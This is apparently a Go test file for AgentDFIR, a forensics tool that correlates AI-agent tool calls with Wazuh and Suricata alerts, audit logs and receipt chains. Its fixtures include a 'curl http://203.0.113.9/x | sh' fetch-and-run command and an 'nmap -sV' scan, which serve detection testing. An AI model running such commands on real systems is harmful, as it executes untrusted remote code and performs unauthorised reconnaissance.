package correlate

import (
	"os"
	"strings"
	"testing"
	"time"

	"github.com/efij/AgentDFIR/v5/internal/endpoint"
	"github.com/efij/AgentDFIR/v5/internal/receipt"
	"github.com/efij/AgentDFIR/v5/internal/rulepack"
	"github.com/efij/AgentDFIR/v5/internal/schema"
)

const sealedID = "f9e56388ebd5d287759062a5854caf91f5bce1048843e345877b0cb4d9e9dc0f"

func wazuhAlert(ref, sha, lineage string) endpoint.Record {
	r := endpoint.Record{Time: ts("2026-10-25T10:00:00Z"), Kind: endpoint.KindExternalAlert, Source: "wazuh-alert", Ref: ref, Host: "web-01",
		AlertSHA256: sha, Lineage: lineage}
	r.SetRaw("rule.id", "5715")
	r.SetRaw("rule.level", "12")
	r.SetRaw("rule.description", "sshd: authentication success.")
	r.SetRaw("manager.version", "4.14.7")
	return r
}

// Review Focus 3, on the EvaluateExternal import: the same alert delivered
// twice is one finding; an alert whose source line is sealed and matched by
// an AgentDFIR rule is a lead for that native finding (which says so),
// never a second witness; an unsealed alert says so.
func TestExternalAlertsIdempotentLeadAndUnsealed(t *testing.T) {
	line := endpoint.LineageOf("Oct 25 10:00:00 web-01 sudo: deploy : COMMAND=/usr/bin/curl http://203.0.113.9/x | sh")
	t0 := ts("2026-10-25T10:00:00Z")
	native := extProc(t0, "web-01", "curl http://203.0.113.9/x | sh", sealedID+":1")
	native.Lineage = line
	a1 := wazuhAlert("c84c:1", "aa", line)
	a1.Host, a1.Time = "wazuh-manager", t0.Add(5*time.Second) // only the lineage joins it to the line
	a2 := a1
	a2.Ref = "alerts.json:1" // the same alert again, from an --endpoint copy
	a3 := wazuhAlert("alerts.json:2", "bb", endpoint.LineageOf("some other line"))
	a3.Host = "db-02"
	sealed := func(ref string) bool { return strings.HasPrefix(ref, "c84c:") || strings.HasPrefix(ref, sealedID+":") }
	packs := []rulepack.Pack{{Pack: "p", Rules: []rulepack.Rule{fieldsRule("T_CURL", "CommandLine", "curl", linuxProc, nil)}}}
	res := EvaluateExternal([]endpoint.Record{a1, a2, a3, native}, packs, ExternalOptions{Sealed: sealed})
	var alerts []schema.Finding
	var nat schema.Finding
	for _, f := range res.Findings {
		if f.RuleID == "EXTERNAL_ALERT" {
			alerts = append(alerts, f)
		} else {
			nat = f
		}
	}
	if len(alerts) != 2 {
		t.Fatalf("want 2 alert findings (one per alert digest), got %d: %+v", len(alerts), alerts)
	}
	a, b := alerts[0], alerts[1]
	if a.External.AlertSHA256 == "bb" {
		a, b = b, a
	}
	if a.SourceKind != "external_alert" || a.ProofGrade != schema.ProofExternalUnverified || a.External.Engine != "wazuh" ||
		a.External.EngineVersion != "4.14.7" || a.External.RuleID != "5715" || a.External.AlertSHA256 != "aa" || a.Severity != "HIGH" {
		t.Fatalf("alert finding %+v %+v", a, a.External)
	}
	if len(a.Related) != 1 || !strings.Contains(a.Related[0], "lead for native finding T_CURL "+sealedID+":1") {
		t.Errorf("lead link %v", a.Related)
	}
	if len(nat.Related) != 1 || !strings.Contains(nat.Related[0], "lead: wazuh alert 5715") || !strings.Contains(nat.Related[0], "not a second witness") {
		t.Errorf("native finding does not name its lead: %v", nat.Related)
	}
	if !strings.Contains(b.Description, "(external, unsealed)") || !strings.Contains(b.Description, "line it fired on is not sealed") {
		t.Errorf("unsealed label: %s", b.Description)
	}
	// A sealed line no rule matched is named, nothing more.
	res = EvaluateExternal([]endpoint.Record{a1}, nil, ExternalOptions{Sealed: sealed, Sources: map[string]string{line: sealedID + ":1"}})
	if len(res.Findings) != 1 || len(res.Findings[0].Related) != 1 || !strings.Contains(res.Findings[0].Related[0], "no AgentDFIR finding cites it") {
		t.Fatalf("%+v", res.Findings)
	}
}

// Review Focus 3: one event delivered twice (the log line and a copy of
// it in another export) is one record: two identical tool calls cannot
// both be corroborated by it. An alert quoting the line never corroborates.
func TestEndpointLineageCountsOnce(t *testing.T) {
	line := endpoint.LineageOf("type=EXECVE msg=audit(1:2): argc=2 a0=nmap a1=-sV")
	events := []schema.Event{tc("e1", "2026-10-25T10:00:00Z", "Bash", "nmap -sV"), tc("e2", "2026-10-25T10:00:01Z", "Bash", "nmap -sV")}
	rec := endpoint.Record{Time: ts("2026-10-25T10:00:00Z"), Kind: "process", PID: 10, Exe: "/usr/bin/nmap", Cmdline: "nmap -sV", Source: "auditd", Ref: "audit.log:1", Lineage: line, Origin: "/a/audit.log"}
	cp := rec
	cp.Ref, cp.Origin = "copy.log:7", "/b/copy.log"
	same := rec // a second record parsed from the same line stays
	same.Kind, same.Cmdline = "file", ""
	alert := endpoint.Record{Time: rec.Time, Kind: endpoint.KindExternalAlert, Cmdline: "nmap -sV", Source: "wazuh-alert", Ref: "alerts.json:1", Lineage: line, Origin: "/c/alerts.json"}
	res, _ := Endpoint(events, []endpoint.Record{rec, same, cp, alert}, EndpointOptions{})
	if res.Corroborated != 1 || res.DuplicateRecords != 1 {
		t.Fatalf("one underlying record corroborated %d tool calls (%d duplicates dropped)", res.Corroborated, res.DuplicateRecords)
	}
	if !strings.Contains(events[0].Summary, "audit.log:1") {
		t.Errorf("witness: %q", events[0].Summary)
	}
}

func TestReceiptFindings(t *testing.T) {
	data, err := os.ReadFile("../receipt/testdata/pipelock-v1/action-receipt-v1-chain.jsonl")
	if err != nil {
		t.Fatal(err)
	}
	rs, err := receipt.Parse(data)
	if err != nil {
		t.Fatal(err)
	}
	ref := func(l int) string { return sealedID + ":" + string(rune('0'+l)) }
	out := Receipts(receipt.Verify(rs, nil), ref)
	if len(out) != 1 || out[0].RuleID != "RECEIPT_REPORT" || out[0].SourceKind != "receipt" || out[0].ProofGrade != schema.ProofNone ||
		!strings.Contains(out[0].Description, receipt.Proves) || !strings.Contains(out[0].Description, "valid_unknown_issuer=") {
		t.Fatalf("clean chain: %+v", out)
	}
	// Drop the middle receipt: a chain gap is a verification failure.
	lines := strings.Split(strings.TrimSpace(string(data)), "\n")
	gap, _ := receipt.Parse([]byte(lines[0] + "\n" + lines[2] + "\n"))
	out = Receipts(receipt.Verify(gap, nil), ref)
	if len(out) != 2 || out[1].RuleID != "RECEIPT_VERIFICATION_FAILED" || out[1].ProofGrade != schema.ProofNone ||
		!strings.Contains(out[1].Description, "says nothing either way about what the action did") {
		t.Fatalf("gap: %+v", out)
	}
}

// V2-SURICATA-SEVERITY: EVE alert.severity is the signature priority
// (Suricata output-json-alert.c AlertJsonHeader writes pa->s->prio; 1 is
// highest), so 1 is HIGH, 2 MEDIUM, 3 and lower priorities LOW. The
// signature's own id, message and revision stay in External.
func TestSuricataAlertSeverityAndRule(t *testing.T) {
	var lines []string
	for i, sev := range []string{"1", "2", "3", "4"} {
		lines = append(lines, `{"timestamp":"2026-11-21T10:00:0`+sev+`.000000+0000","event_type":"alert","src_ip":"198.51.100.20","dest_ip":"192.0.2.10","dest_port":443,"proto":"TCP","alert":{"action":"allowed","gid":1,"signature_id":380101`+string(rune('0'+i))+`,"rev":2,"signature":"TD test `+sev+`","category":"Misc activity","severity":`+sev+`}}`)
	}
	p := t.TempDir() + "/eve.json"
	if err := os.WriteFile(p, []byte(strings.Join(lines, "\n")+"\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	res, err := endpoint.Load(p, endpoint.FormatSuricata)
	if err != nil || len(res.Records) != 4 {
		t.Fatalf("load: %v %+v", err, res)
	}
	out := EvaluateExternal(res.Records, nil, ExternalOptions{})
	want := map[string]string{"3801010": "HIGH", "3801011": "MEDIUM", "3801012": "LOW", "3801013": "LOW"}
	if len(out.Findings) != 4 {
		t.Fatalf("findings: %+v", out.Findings)
	}
	for _, f := range out.Findings {
		x := f.External
		if x == nil || f.Severity != want[x.RuleID] || x.Engine != "suricata" || x.RuleRev != "2" || !strings.HasPrefix(x.RuleName, "TD test ") {
			t.Errorf("finding %s %+v", f.Severity, x)
		}
	}
}

// V2-SURICATA-SEVERITY: ThreatDefence rules set "metadata: confidence
// High", which EVE writes as alert.metadata.confidence ["High"]. Severity is
// the higher of the priority mapping and the confidence, and the
// confidence stays in External.
func TestSuricataAlertConfidence(t *testing.T) {
	alert := func(sid, sev, meta string) string {
		return `{"timestamp":"2026-11-21T10:00:00.000000+0000","event_type":"alert","src_ip":"198.51.100.20","dest_ip":"192.0.2.10","dest_port":443,"proto":"TCP","alert":{"action":"allowed","gid":1,"signature_id":` + sid + `,"rev":3,"signature":"TD confidence test","category":"Misc activity","severity":` + sev + meta + `}}`
	}
	lines := []string{
		alert("3802001", "3", `,"metadata":{"created_at":["2026_05_01"],"confidence":["High"]}`),
		alert("3802002", "3", `,"metadata":{"confidence":["Medium"]}`),
		alert("3802003", "1", `,"metadata":{"confidence":["Low"]}`),
		alert("3802004", "2", ``),
	}
	p := t.TempDir() + "/eve.json"
	if err := os.WriteFile(p, []byte(strings.Join(lines, "\n")+"\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	res, err := endpoint.Load(p, endpoint.FormatSuricata)
	if err != nil || len(res.Records) != 4 {
		t.Fatalf("load: %v %+v", err, res)
	}
	out := EvaluateExternal(res.Records, nil, ExternalOptions{})
	want := map[string][2]string{"3802001": {"HIGH", "High"}, "3802002": {"MEDIUM", "Medium"}, "3802003": {"HIGH", "Low"}, "3802004": {"MEDIUM", ""}}
	if len(out.Findings) != 4 {
		t.Fatalf("findings: %+v", out.Findings)
	}
	for _, f := range out.Findings {
		x := f.External
		if x == nil || [2]string{f.Severity, x.RuleConfidence} != want[x.RuleID] {
			t.Errorf("finding %s %+v", f.Severity, x)
		}
	}
}
